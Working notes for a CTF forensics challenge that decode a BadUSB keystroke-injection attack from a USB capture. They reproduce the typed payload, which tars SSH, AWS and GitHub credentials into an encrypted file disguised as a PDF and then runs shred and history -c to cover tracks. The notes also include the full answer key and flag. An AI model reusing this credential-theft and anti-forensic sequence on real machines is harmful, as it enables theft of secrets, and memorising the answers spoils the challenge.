# Mahlzeit - working notes (ledger)

Event: idktheCTF 2026, misc/forensics, 400 pts, 84 solves, author ___jason___.
Handout: `mahlzeit.zip` -> `mahlzeit/{README.txt, capture.pcapng (8,467,288 B), ir_questions.py}`.
README: Linux usbmon capture of USB bus 1, all times UTC; IT started the capture over SSH at 12:30 UTC and ran `lsusb -v` once; hashes are SHA-256 hex; Q5 path from the drive root; Q9 the passphrase exactly as openssl got it, case matters.

## 1. First look

- `ir_questions.py` asks ten questions and checks each answer with scrypt against a digest; when all ten are right it derives a key from the ten normalized answers and decrypts `FLAG_BOX` (96 bytes, last 32 = HMAC-SHA256). So the checker is a local oracle: any candidate answer can be tested offline.
- Q1 VID:PID, Q2 volume label, Q3 UTC offset, Q4 sha256 of the public key file, Q5 path of the stolen archive on the drive, Q6 sha256 of that file, Q7 PBKDF2 iteration count, Q8 key in the shredded file, Q9 exact openssl passphrase, Q10 AWS access key ID that can assume the release-publishing role.

## 2. pcapng / usbmon

- pcapng, interface linktype 220 (USB_LINUX_MMAPPED), 8396 packets. Header 64 bytes: id(8) type(1) xfer(1) epnum(1) devnum(1) busnum(2) flag_setup(1) flag_data(1) ts_sec(8) ts_usec(4) status(4) length(4) len_cap(4) setup[8] interval(4) start_frame(4) xfer_flags(4) ndesc(4); payload after the header (setup is inside the header).
- Devices on bus 1: dev 1 root hub (xHCI), dev 2 Logitech USB Keyboard (ep 0x81 interrupt, 90 reports), dev 3 USB Optical Mouse (2371 reports), dev 7 from 12:40:56.685 to 12:42:55.977.
- dev 7: device descriptor `12 01 00 02 00 00 00 40 81 07 67 55 26 01 ...` -> VID 0x0781, PID 0x5567 (SanDisk Cruzer Blade). Strings: "SanDisk", "Cruzer Blade", serial. Configuration: interface 0 mass storage (class 08/06/50, bulk OUT 0x02, bulk IN 0x81, 512 B), interface 1 HID boot keyboard (class 03/01/01, interrupt IN 0x83, 8 B, report descriptor = standard 8-byte boot keyboard: mods, reserved, 6 keycodes).
- dev 2 typed on the real keyboard: "bin kurz essn<BS>en, bis spät<BS>gleich" and "MAHLZEIT" (CapsLock on, LED report 0x03). The engineer went to lunch.
- dev 7 is a BadUSB: a stick with a hidden keyboard that types the payload.

## 3. Decoding the keyboard (German layout)

- LED SET_REPORT control transfers (bm 0x21, bReq 0x09, wValue 0x0200, wIndex 1, 1 byte) give NumLock (bit0) and CapsLock (bit1): 0x03 at plug-in, 0x01 after the first CapsLock, etc.
- Layout is German QWERTZ: Y and Z swapped, Shift+2 = ", Shift+4 = $, Shift+7 = /, Shift+8 = (, Shift+9 = ), AltGr+< = |, AltGr++ = ~, AltGr+Q = @, 0x38 = -/_ , 0x36 = ,/; , 0x37 = ./: , 0x64 = < > |.
- Dead keys: 0x35 is ^ (circumflex dead key: ^ then Space = ^), 0x2e is ´ (acute dead key: ´ then e = é).
- Keypad: KP. with NumLock on is a comma on German keypads (0x63 -> ','), not a dot.
- CapsLock is toggled by the payload (0x39) to type $USER and CONF-SWAG in capitals; the LED report follows 2 ms later.
- First keystroke: LCtrl+LAlt+T (0x05 + 0x17) opens a terminal.

## 4. The transcript

1. `cd /media/$USER/CONF-SWAG` (KP Enter).
2. `openssl rand -hex 32 > k` (writes k at 12:41:11.730, 65 bytes = 64 hex + \n, cluster 11).
3. Decoy line (cancelled with Ctrl+C at 12:41:36.258):
   `tar czf - -C ~ .ssh .aws .config/gh | openssl enc -aes-256-cbc -pbkdf2 -iter 600000 -salt -pass "pass:$(cat k)"'}^ 1~ü4LO:y´er' -out '.Trash-1000/files/README (copy).txt'`
4. Second line: `tar czf ... | openssl enc -aes-256-cbc -pbkdf2 -iter 428[Left][BS][Right]20 -salt -out '.Trash-1000/files/Agenda (copy).pdf' -pass "pass:$(cat k)"'~^ 0S*Ec4,<TAB>ä<ST9x_...` then edits (BS held, c-§, Left Left, BS, End, ´e $ '), 4x Ctrl+W, BS, Left held, Ctrl+Y, Space, End, Enter at 12:42:09.535.
5. Up Up Home Right x8 DEL x16 -> `openssl pkeyutl -encrypt -pubin -inkey .sys/pub.pem -in k -out .sys/k.bin` (Enter 12:42:25.977, k.bin written 12:42:26.000).
6. `shred -n1 -z -u k` (Enter 12:42:29.128; random pass, zero pass, unlink).
7. `cd; history -c; exit` (12:42:33.523).

## 5. Auto-repeat

- The HID reports show a held key as one long report. GNOME defaults: 500 ms delay, 30 ms period.
- '0' (0x27) held 12:41:49.558..50.103 (545 ms): repeats at +500 and +530 -> typed 4820 becomes 482000. Q7 = 482000 (checked against ir_questions.py: correct).
- Backspace (0x2a) held 12:42:03.872..04.477 (605 ms): 4 repeats -> deletes `_x9TS` (5 chars).
- Left (0x50) held 12:42:07.080..08.795 (1715 ms): 41 repeats -> 42 lefts.

## 6. The passphrase (Q9)

- First wrong idea: the passphrase is the k key (because `-pass "pass:$(cat k)"`). Q9 rejected the key; decrypting the archive with the key at 482000 iterations failed (bad decrypt).
- Second wrong idea: the shell is zsh (zsh backward-kill-word kills differently and leaves `"pass:$(cat k)"` intact). Simulating zsh gave only key / key+space / `$ (cat k)` / empty / leading-space key. None matched Q9.
- The right model is bash readline:
  - Ctrl+W is `unix-word-rubout` (whitespace-delimited). Four cuts, each prepended to the kill ring:
    1. `ä<-§é$'` (up to the TAB)
    2. `k)"'~^0S*Ec4,<TAB>` (up to the space after `cat`)
    3. `"pass:$(cat ` (up to the space after `-pass`)
    4. `-pass ` (up to the space after the path quote)
    kill ring = `-pass "pass:$(cat k)"'~^0S*Ec4,<TAB>ä<-§é$'`
  - Backspace removes the trailing space -> line is `tar czf ... -salt -out '.Trash-1000/files/Agenda (copy).pdf'` (132 chars).
  - Left x42 -> cursor at column 90, right before `-out`.
  - Ctrl+Y (the physical Y key on QWERTZ is HID usage 0x1d, so Ctrl+Y = yank, not Ctrl+Z) yanks the ring there, moving `-pass ...` in front of `-out`.
  - Space, End, Enter. Final line:
    `tar czf - -C ~ .ssh .aws .config/gh | openssl enc -aes-256-cbc -pbkdf2 -iter 482000 -salt -pass "pass:$(cat k)"'~^0S*Ec4,<TAB>ä<-§é$' -out '.Trash-1000/files/Agenda (copy).pdf'`
  - Adjacent quoted words concatenate: `"pass:$(cat k)"` + `'~^0S*Ec4,<TAB>ä<-§é$'` -> `pass:daae...6c2a~^0S*Ec4,<TAB>ä<-§é$`. The TAB is inside the single quotes so it survives.
- Q9 = `daae0c607a7c10bbd468fd2ae60ee17d3d82e392d27f2367f18c1f3c14b86c2a~^0S*Ec4,<TAB>ä<-§é$` (80 chars, real TAB). ir_questions.py: correct.

## 7. The drive (Q2, Q3, Q4, Q5, Q6, Q8)

- SCSI bulk-only: CBW `USBC` (31 B) + data + CSW `USBS` (13 B). READ(10)/WRITE(10) LBAs; partition at LBA 2048, FAT32, 16 sectors/cluster, 32 reserved, 2 FATs of 14649 sectors, root cluster 2, data at LBA 31378.
- Volume label CONF-SWAG (boot sector 71..82).
- FAT timestamps are local time; the archive's FAT create time is 13:42:09 while its first write is at 12:42:09 UTC -> offset +01:00 (same on k: 13:41:11 vs 12:41:11).
- `.sys/pub.pem` (451 B, cluster 16): sha256 a0af6c4adaa3fd2f07dc3dcb38f1d024f6681542b15c12d31897efb3dbe1bae9.
- `.Trash-1000/files/Agenda (copy).pdf` (54160 B, clusters 12,13,14,20,21,23,24): sha256 901978c5a444e8de36e2e18b2c51b6a3bf49338f91ec80d0e4dc72cdec3b0e76. Starts with `Salted__` + salt ef7e16d9ac317ca1: openssl enc output, not a PDF.
- k: created at 12:41:11.730 (write of 512 B to LBA 31522 = cluster 11, 64 hex + \n); shred overwrote cluster 11 at 12:42:29 with random then zeros and unlinked it. The original write is still in the capture -> key daae0c607a7c10bbd468fd2ae60ee17d3d82e392d27f2367f18c1f3c14b86c2a.
- k.bin = 256 B RSA encryption of k with pub.pem (pkeyutl, written 12:42:26.000).

## 8. Archive contents (Q10)

`openssl enc -d -aes-256-cbc -pbkdf2 -iter 482000 -pass file:pw_q9.bin` with the Q9 passphrase -> gzip -> tar:
- .ssh/{id_ed25519, id_ed25519.pub, config, known_hosts (97200 B)}
- .aws/config: `[profile publish] role_arn = arn:aws:iam::735007539793:role/ReleasePublisher, source_profile = build`
- .aws/credentials: `[default] AKIARRCS45JQY72MBIST`, `[build] AKIAP5AW4CPHDZFEACTG`, `[sandbox] AKIABG5E55N4SHNO47Z2`
- .config/gh/{hosts.yml, config.yml}
The publish profile assumes ReleasePublisher with the `build` profile credentials -> AKIAP5AW4CPHDZFEACTG.

## 9. Final answers

1. 0781:5567
2. CONF-SWAG
3. +01:00
4. a0af6c4adaa3fd2f07dc3dcb38f1d024f6681542b15c12d31897efb3dbe1bae9
5. .Trash-1000/files/Agenda (copy).pdf
6. 901978c5a444e8de36e2e18b2c51b6a3bf49338f91ec80d0e4dc72cdec3b0e76
7. 482000
8. daae0c607a7c10bbd468fd2ae60ee17d3d82e392d27f2367f18c1f3c14b86c2a
9. daae0c607a7c10bbd468fd2ae60ee17d3d82e392d27f2367f18c1f3c14b86c2a~^0S*Ec4,<TAB>ä<-§é$
10. AKIAP5AW4CPHDZFEACTG

`python3 ir_questions.py --answers answers.txt` -> All 10 right. Flag: idk{th3_c4ptur3_r3m3mb3rs_wh4t_shr3d_f0rg0t_a8089bc9}

## 10. CyberChef route (online tool check)

- The capture stages (usbmon pcapng, HID decoding, bash line editing, SCSI replay, FAT32) are not possible in CyberChef: it has no usbmon parser, HID decoder or filesystem reader. Those stay in `solve/mahlzeit/solve.py` (or Wireshark + manual work).
- The openssl decryption and tar reading are doable in stock CyberChef with the Q9 passphrase and the ciphertext (archive bytes 16.. end):
  1. `Derive PBKDF2 key`: passphrase UTF8 = Q9, key size 384 bits, iterations 482000, SHA256, salt Hex ef7e16d9ac317ca1 -> 96 hex = key 4528cd2492757dcc545eaf784cd2e0077a1542a7fc146b760080b7a4d3fe28d5 || IV e34f29cdc8541a8664665e32c394b02d (matches Python PBKDF2).
  2. `AES Decrypt`: key/IV Hex, CBC, Input Hex, Output Raw -> `Gunzip` -> `Untar` (11 files) or `Strings` + `Find / Replace` (`[\s\S]*?(?=\[default\])`) -> the `[default]`, `[build]`, `[sandbox]` credentials block, `[build]` = AKIAP5AW4CPHDZFEACTG.
- Screenshots: assets/05-cyberchef-pbkdf2.png, 07-cyberchef-untar.png, 06-cyberchef-credentials.png (taken from a local mirror of the same CyberChef static build, served on 127.0.0.1:8765, driven with Playwright: work/mahlzeit/scr/cc_local.mjs and cc_creds.mjs).

## 11. Evidence images

- 01-challenge.png: dialog cropped and boxed (annotate.py, yellow box around the description).
- 02-solver.png: kterm_shot render of out/run.log (raw: out/solver_raw.png) with yellow boxes + right-margin labels (annotate_mahlzeit.py): executed line, iteration count, archive lines, passphrase, Q10, flag.
- 03-keystrokes.png, 04-timeline.png: diagrams (make_figs.py).
- 05/06/07-cyberchef-*.png: CyberChef captures (raw: out/cc_step1_pbkdf2_raw.png, cc_step3_credentials_raw.png, cc_step2_untar_raw.png) with yellow boxes + labels (annotate_mahlzeit.py).
- Regenerate all: python scripts/kterm_shot.py work/mahlzeit/out/run.log work/mahlzeit/out/solver_raw.png --cwd "~/idktheCTF" --title "zham@kali: ~/idktheCTF" && python work/mahlzeit/scr/annotate_mahlzeit.py
